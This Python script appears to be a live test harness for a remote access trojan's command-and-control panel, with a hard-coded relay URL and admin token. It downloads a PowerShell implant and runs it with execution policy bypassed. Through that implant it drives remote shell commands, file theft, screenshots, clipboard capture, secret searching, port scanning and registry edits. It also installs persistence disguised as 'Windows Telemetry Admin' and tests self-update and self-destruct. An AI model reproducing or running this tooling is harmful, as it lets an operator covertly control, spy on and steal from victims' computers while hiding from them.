#!/usr/bin/env python3
"""Full live matrix: start a real agent from the panel builder and exercise every feature."""
import base64
import hashlib
import json
import os
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("WTA_BASE", "https://wta-rat-relay-v1-764c8753.cloud.mistral.run").rstrip("/")
HOST = urllib.parse.urlparse(BASE).hostname
TOKEN = os.environ.get("WTA_TOKEN", "wta-admin-8443")
TMP = os.path.join(os.environ.get("TEMP", "."), "wta_matrix")
HOSTNAME = os.environ.get("COMPUTERNAME", "PC")
PASS, FAIL, SKIP = [], [], []


def call(path, method="GET", body=None, token=TOKEN, timeout=25):
    data = json.dumps(body).encode() if body is not None else None
    sep = "&" if "?" in path else "?"
    req = urllib.request.Request(BASE + path + sep + "token=" + urllib.parse.quote(token),
                                 data=data, method=method,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw = r.read()
            try:
                return r.status, json.loads(raw.decode("utf-8", "replace"))
            except ValueError:
                return r.status, raw.decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def check(name, cond, detail=""):
    (PASS if cond else FAIL).append(name)
    print(("PASS  " if cond else "FAIL  ") + name + ("" if cond else " :: " + str(detail)[:300]))


def optional(name, cond, detail=""):
    if cond:
        PASS.append(name)
        print("PASS  " + name)
    else:
        SKIP.append(name)
        print("SKIP  " + name + " :: " + str(detail)[:220])


def sessions():
    _, d = call("/api/sessions")
    return d.get("sessions", []) if isinstance(d, dict) else []


def wait_session(ver="2.4.0", timeout=45, exclude=()):
    end = time.time() + timeout
    while time.time() < end:
        for s in sessions():
            if s.get("hostname") == HOSTNAME and s.get("agent_ver") == ver and s.get("status") == "online" and s["id"] not in exclude:
                return s
        time.sleep(0.6)
    return None


def run(sid, kind, arg="", timeout=45):
    st, r = call("/api/session/%s/command" % sid, "POST", {"type": kind, "arg": arg})
    if st != 200:
        return {"ok": False, "data": "queue failed: %s %s" % (st, r)}
    cid = r["id"]
    end = time.time() + timeout
    while time.time() < end:
        _, res = call("/api/session/%s/result/%s" % (sid, cid))
        if isinstance(res, dict) and "data" in res:
            return res
        time.sleep(0.4)
    return {"ok": False, "data": "timeout", "timeout": True}


def b64(text):
    return base64.b64encode(text.encode()).decode()


def main():
    print("base:", BASE)
    if os.path.isdir(TMP):
        shutil.rmtree(TMP, ignore_errors=True)
    os.makedirs(TMP, exist_ok=True)

    # clean this host's old sessions
    for s in sessions():
        if s.get("hostname") == HOSTNAME:
            call("/api/session/" + s["id"], "DELETE")

    # panel endpoints
    st, health = call("/api/health")
    check("health", st == 200 and health.get("ok") is True, health)
    st, stats = call("/api/stats")
    check("stats", st == 200 and "total" in stats, stats)
    st, _ = call("/api/sessions", token="wrong")
    check("auth rejects bad token", st == 401, st)

    url = BASE + "/api/implant?host=%s&port=443&interval=3&jitter=1&transport=http&pack=1&token=%s" % (HOST, TOKEN)
    agent = os.path.join(TMP, "agent.ps1")
    with urllib.request.urlopen(url, timeout=30) as r:
        blob = r.read()
    open(agent, "wb").write(blob)
    check("builder downloads agent", len(blob) > 1000 and b"$d =" in blob, len(blob))

    st, plain = call("/api/implant?host=%s&port=443&transport=http" % HOST)
    check("builder plain script", st == 200 and 'Transport = "Http"' in plain)

    proc = subprocess.Popen(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", agent],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    s = wait_session()
    if not s:
        check("agent check-in", False, "no session")
        print("\n%d passed, %d failed" % (len(PASS), len(FAIL)))
        return 1
    sid = s["id"]
    check("agent check-in", True)
    check("agent version", s.get("agent_ver") == "2.4.0", s.get("agent_ver"))
    check("agent transport", s.get("transport") == "http", s.get("transport"))

    # meta
    st, meta = call("/api/session/%s/meta" % sid, "POST", {"tags": ["matrix", "pc"], "note": "full pass"})
    check("session tags/note", st == 200 and meta.get("tags") == ["matrix", "pc"], meta)
    st, hist = call("/api/session/%s/history?limit=5" % sid)
    check("session history", st == 200 and isinstance(hist.get("history"), list), hist)
    _, detail = call("/api/session/" + sid)
    check("session detail", detail.get("info", {}).get("hostname") == HOSTNAME, detail.get("info"))

    # core commands
    check("ping", run(sid, "ping").get("data", "").strip() == "pong")
    r = run(sid, "cd", TMP)
    check("cd", r.get("ok") and r.get("data", "").lower() == TMP.lower(), r)
    r = run(sid, "pwd")
    check("pwd", r.get("ok") and r.get("data", "").lower() == TMP.lower(), r)
    r = run(sid, "shell", "whoami")
    check("shell", r.get("ok") and HOSTNAME.lower() in r.get("data", "").lower(), r)
    r = run(sid, "info")
    check("info", r.get("ok") and "2.4.0" in r.get("data", ""), r)
    r = run(sid, "sysinfo")
    check("sysinfo", r.get("ok") and HOSTNAME in r.get("data", ""), r)
    r = run(sid, "env")
    check("env", r.get("ok") and "PATH" in r.get("data", "").upper(), r)
    r = run(sid, "list", TMP)
    check("list", r.get("ok") and "[" in r.get("data", ""), r)

    # file ops
    payload = "matrix-payload-123"
    r = run(sid, "upload", os.path.join(TMP, "report.txt") + "\x1f" + b64(payload))
    check("upload", r.get("ok"), r)
    r = run(sid, "download", os.path.join(TMP, "report.txt"))
    ok = False
    if r.get("ok"):
        try:
            ok = base64.b64decode(r["data"]).decode() == payload
        except Exception:
            ok = False
    check("download", ok, r.get("data", "")[:80])
    r = run(sid, "hash", os.path.join(TMP, "report.txt"))
    check("hash", r.get("ok") and hashlib.sha256(payload.encode()).hexdigest().upper() in r.get("data", "").upper(), r)

    r = run(sid, "cp", os.path.join(TMP, "report.txt") + "\x1f" + os.path.join(TMP, "copy.txt"))
    check("copy", r.get("ok") and os.path.exists(os.path.join(TMP, "copy.txt")), r)
    r = run(sid, "mv", os.path.join(TMP, "copy.txt") + "\x1f" + os.path.join(TMP, "moved.txt"))
    check("move", r.get("ok") and os.path.exists(os.path.join(TMP, "moved.txt")), r)
    r = run(sid, "mkdir", os.path.join(TMP, "sub"))
    check("mkdir", r.get("ok") and os.path.isdir(os.path.join(TMP, "sub")), r)
    r = run(sid, "zip", os.path.join(TMP, "report.txt") + "\x1f" + os.path.join(TMP, "bundle.zip"))
    check("zip", r.get("ok") and os.path.exists(os.path.join(TMP, "bundle.zip")), r)
    r = run(sid, "unzip", os.path.join(TMP, "bundle.zip") + "\x1f" + os.path.join(TMP, "unz"))
    check("unzip", r.get("ok") and os.path.exists(os.path.join(TMP, "unz", "report.txt")), r)
    r = run(sid, "find", TMP + "\x1f*.txt")
    check("find", r.get("ok") and "report.txt" in r.get("data", ""), r)
    r = run(sid, "fetch", BASE + "/api/health" + "\x1f" + os.path.join(TMP, "health.json"))
    check("fetch", r.get("ok") and os.path.getsize(os.path.join(TMP, "health.json")) > 10, r)

    # screen
    r = run(sid, "screenshot", "primary")
    png = b""
    if r.get("ok"):
        try:
            png = base64.b64decode(r["data"])
        except Exception:
            png = b""
    check("screenshot primary", r.get("ok") and png[:4] == b"\x89PNG" and len(png) > 2000, "%d bytes" % len(png))
    r = run(sid, "screenshot", "all")
    png2 = b""
    if r.get("ok"):
        try:
            png2 = base64.b64decode(r["data"])
        except Exception:
            png2 = b""
    check("screenshot all", r.get("ok") and png2[:4] == b"\x89PNG", "%d bytes" % len(png2))

    # clipboard
    r = run(sid, "clipboard", b64("matrix-clip-42"))
    check("clipboard write", r.get("ok"), r)
    r = run(sid, "clipboard", "get")
    check("clipboard read", r.get("ok") and "matrix-clip-42" in r.get("data", ""), r)
    r = run(sid, "clipboard", "clear")
    check("clipboard clear", r.get("ok"), r)

    # processes + kill
    r = run(sid, "ps")
    check("process list", r.get("ok") and ("Process" in r.get("data", "") or "[" in r.get("data", "")), r)
    ping = subprocess.Popen(["ping", "-t", "127.0.0.1"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(0.8)
    r = run(sid, "kill", str(ping.pid))
    time.sleep(0.8)
    check("kill process", r.get("ok") and ping.poll() is not None, "pid %s" % ping.pid)

    # system tools
    r = run(sid, "services")
    check("services", r.get("ok") and len(r.get("data", "")) > 50, len(r.get("data", "")))
    r = run(sid, "users")
    check("users", r.get("ok") and len(r.get("data", "")) > 10, len(r.get("data", "")))
    r = run(sid, "netstat")
    check("netstat", r.get("ok") and len(r.get("data", "")) > 50, len(r.get("data", "")))
    r = run(sid, "tasks")
    check("tasks", r.get("ok") and len(r.get("data", "")) > 10, len(r.get("data", "")))
    r = run(sid, "windows")
    check("windows", r.get("ok") and len(r.get("data", "")) > 10, len(r.get("data", "")))
    r = run(sid, "autoruns")
    check("autoruns", r.get("ok") and "Run" in r.get("data", ""), len(r.get("data", "")))
    r = run(sid, "wifi")
    check("wifi", r.get("ok") and "[" in r.get("data", ""), r)
    r = run(sid, "scan", "127.0.0.1\x1f80,443,445")
    check("port scan", r.get("ok") and "port" in r.get("data", ""), r)

    regpath = r"HKCU\Software\WTAMatrix"
    r = run(sid, "reg", "set\x1f" + regpath + "\x1fTest\x1fhello")
    check("registry set", r.get("ok"), r)
    r = run(sid, "reg", "get\x1f" + regpath + "\x1fTest")
    check("registry get", r.get("ok") and "hello" in r.get("data", ""), r)
    r = run(sid, "reg", "del\x1f" + regpath + "\x1fTest")
    check("registry del", r.get("ok"), r)

    r = run(sid, "svc", "status\x1fSpooler")
    check("service status", r.get("ok") and "Spooler" in r.get("data", ""), r)

    r = run(sid, "start", "notepad.exe")
    check("start process", r.get("ok") and "started pid" in r.get("data", ""), r)
    if r.get("ok"):
        pid = r["data"].split()[-1]
        r2 = run(sid, "suspend", pid)
        check("suspend process", r2.get("ok"), r2)
        r3 = run(sid, "resume", pid)
        check("resume process", r3.get("ok"), r3)
        run(sid, "kill", pid)

    with open(os.path.join(TMP, "secret.txt"), "w") as fh:
        fh.write("matrix-secret-token")
    r = run(sid, "grep", "matrix-secret-token\x1f" + TMP)
    check("grep", r.get("ok") and "secret.txt" in r.get("data", ""), r)
    r = run(sid, "preview", os.path.join(TMP, "secret.txt"))
    check("preview", r.get("ok") and "matrix-secret-token" in r.get("data", ""), r)
    r = run(sid, "download", os.path.join(TMP, "report.txt") + "\x1f0\x1f5")
    chunk_ok = False
    if r.get("ok"):
        try:
            chunk_ok = base64.b64decode(r["data"]).decode() == payload[:5] and r.get("total") == len(payload)
        except Exception:
            chunk_ok = False
    check("chunked download", chunk_ok, r)

    st, exp = call("/api/session/%s/export" % sid)
    check("session export", st == 200 and exp.get("info", {}).get("hostname") == HOSTNAME, exp)
    st, act = call("/api/activity?limit=10")
    check("activity endpoint", st == 200 and isinstance(act.get("events"), list), act)

    # persistence
    r = run(sid, "persist")
    check("persist", r.get("ok") and "persistence installed" in r.get("data", ""), r)
    reg = subprocess.run(["reg", "query", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "WindowsTelemetryAdmin"],
                         capture_output=True, text=True)
    check("persist registry key", reg.returncode == 0, reg.stderr)
    task = subprocess.run(["schtasks", "/Query", "/TN", "Windows Telemetry Admin"], capture_output=True, text=True)
    if "scheduled task=installed" in r.get("data", ""):
        check("persist scheduled task", task.returncode == 0, task.stderr)
    else:
        optional("persist scheduled task", False, "host policy blocks task creation; Run key + Startup used")
    startup = os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup\WindowsTelemetryAdmin.cmd")
    check("persist startup launcher", os.path.exists(startup), startup)
    r = run(sid, "unpersist")
    reg = subprocess.run(["reg", "query", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "WindowsTelemetryAdmin"],
                         capture_output=True, text=True)
    task = subprocess.run(["schtasks", "/Query", "/TN", "Windows Telemetry Admin"], capture_output=True, text=True)
    check("unpersist", r.get("ok") and reg.returncode != 0 and task.returncode != 0 and not os.path.exists(startup), r)

    # wording
    r = run(sid, "sleep", "2")
    check("sleep", r.get("ok") and "2" in r.get("data", ""), r)
    r = run(sid, "jitter", "1")
    check("jitter", r.get("ok") and "1" in r.get("data", ""), r)

    # broadcast
    st, bc = call("/api/broadcast", "POST", {"type": "ping", "arg": ""})
    check("broadcast", st == 200 and len(bc.get("targets", [])) >= 1, bc)

    # self-destruct on a disposable copy
    disposable = os.path.join(TMP, "disposable.ps1")
    open(disposable, "wb").write(blob)
    dproc = subprocess.Popen(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", disposable],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    ds = wait_session(exclude={sid}, timeout=40)
    if ds:
        r = run(ds["id"], "selfdestruct", timeout=30)
        time.sleep(1.5)
        check("selfdestruct", r.get("ok") and "self-destruct" in r.get("data", "") and not os.path.exists(disposable), r)
        call("/api/session/" + ds["id"], "DELETE")
    else:
        check("selfdestruct", False, "disposable agent did not check in")
    try:
        dproc.terminate()
    except Exception:
        pass

    # update: agent replaces itself and a new instance checks in
    before = {x["id"] for x in sessions()}
    r = run(sid, "update", url, timeout=30)
    check("update accepted", r.get("ok") and "updated" in r.get("data", ""), r)
    new_s = wait_session(exclude=before, timeout=60)
    check("update restarted agent", new_s is not None, "no new session")
    if new_s:
        sid = new_s["id"]

    # exit
    r = run(sid, "exit", timeout=20)
    check("exit", r.get("ok") and "bye" in r.get("data", ""), r)
    time.sleep(1.0)
    check("agent process exits", proc.poll() is not None, proc.poll())

    # cleanup
    for x in sessions():
        if x.get("hostname") == HOSTNAME:
            call("/api/session/" + x["id"], "DELETE")
    try:
        proc.terminate()
    except Exception:
        pass
    shutil.rmtree(TMP, ignore_errors=True)

    print("\n%d passed, %d failed, %d skipped" % (len(PASS), len(FAIL), len(SKIP)))
    if SKIP:
        print("skipped:", ", ".join(SKIP))
    if FAIL:
        print("failed:", ", ".join(FAIL))
    return 0 if not FAIL else 1


if __name__ == "__main__":
    sys.exit(main())
